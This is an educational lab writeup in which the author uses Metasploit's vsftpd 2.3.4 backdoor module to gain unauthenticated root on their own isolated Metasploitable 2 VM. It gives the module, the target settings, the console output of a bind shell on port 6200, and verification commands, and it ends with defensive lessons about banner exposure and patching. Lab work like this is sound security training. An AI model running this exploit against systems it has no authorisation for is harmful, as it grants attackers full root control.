# Writeup #2 — Exploitation: vsftpd 2.3.4 Backdoor Root Shell

**Date:** December 14, 2026

## Objective

Move from recon (Writeup #1) to the first exploitation phase: use Metasploit from Kali to exploit the backdoored vsftpd 2.3.4 FTP service on my own Metasploitable 2 target and get a root shell. All activity is against my own VMs on the isolated VirtualBox internal network (`labnet`), with no internet access for the target.

## Tools

- **Kali Linux** (VirtualBox VM, originally from SAIT ITSC 320) — attacker machine, `192.168.56.100` on `labnet`
- **Metasploitable 2** (VirtualBox VM) — intentionally vulnerable target, `192.168.56.101` on `labnet`, internal network only
- **Metasploit Framework v6.4.99-dev** (`msfconsole`) — 2,572 exploits loaded
  - Module: `exploit/unix/ftp/vsftpd_234_backdoor`
  - Payload: defaulted to `cmd/unix/interact`

## Commands & steps

### 1. Load the exploit module and set the target

```bash
msfconsole
```

```
msf > use exploit/unix/ftp/vsftpd_234_backdoor
[*] No payload configured, defaulting to cmd/unix/interact
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
RHOSTS => 192.168.56.101
```

![Metasploit vsftpd module loaded, RHOSTS set](../screenshots/09-msfconsole-vsftpd-module.png)

### 2. First run — banner confirmed, no session

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[*] 192.168.56.101:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 192.168.56.101:21 - USER: 331 Please specify the password.
[*] Exploit completed, but no session was created.
```

The banner confirmed the target really is running vsFTPd 2.3.4 — the version with the known backdoor — but the first attempt didn't return a session.

![First run: vsFTPd 2.3.4 banner, no session](../screenshots/10-vsftpd-first-run-no-session.png)

### 3. Second run — root shell

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[*] 192.168.56.101:21 - The port used by the backdoor bind listener is already open
[+] 192.168.56.101:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
[*] Command shell session 1 opened (192.168.56.100:45409 -> 192.168.56.101:6200) at 2026-12-14 18:57:18 -0700
```

The first run had already triggered the backdoor, so its bind listener on port 6200 was open when I ran the module again — and this time Metasploit connected straight to it and handed me a shell as **root** (`uid=0`).

![Root shell opened via vsftpd backdoor](../screenshots/11-vsftpd-root-shell.png)

### 4. Verify the shell

My first instinct was to paste the verification commands as one comma-separated line, which the shell rejected (`sh: line 6: whoami,: command not found`) — a good reminder that a raw command shell is not a normal terminal: one command per line, no commas.

![Comma-separated commands rejected by the shell](../screenshots/12-shell-comma-error.png)

Run one at a time:

```
whoami
root
id
uid=0(root) gid=0(root)
hostname
metasploitable
```

Confirmed: full root access on the target, no password needed.

![whoami root, id uid=0, hostname metasploitable](../screenshots/13-root-whoami-id-hostname.png)

## Key takeaway

A single outdated, backdoored service is enough: vsftpd 2.3.4 on port 21 gave unauthenticated root (`uid=0`) on the target in two runs of one Metasploit module, with no credentials at all. Two practical lessons stuck with me: first, "exploit completed, no session" doesn't always mean failure — the first run had triggered the backdoor listener on port 6200, and re-running connected to it; second, a bind shell is a bare `sh`, so commands go one per line. From the defender's side, this is exactly why version/banner exposure matters — the FTP banner alone (`220 (vsFTPd 2.3.4)`) told me the target was exploitable before I sent a single exploit packet, and patching/removing legacy FTP services closes the whole attack.
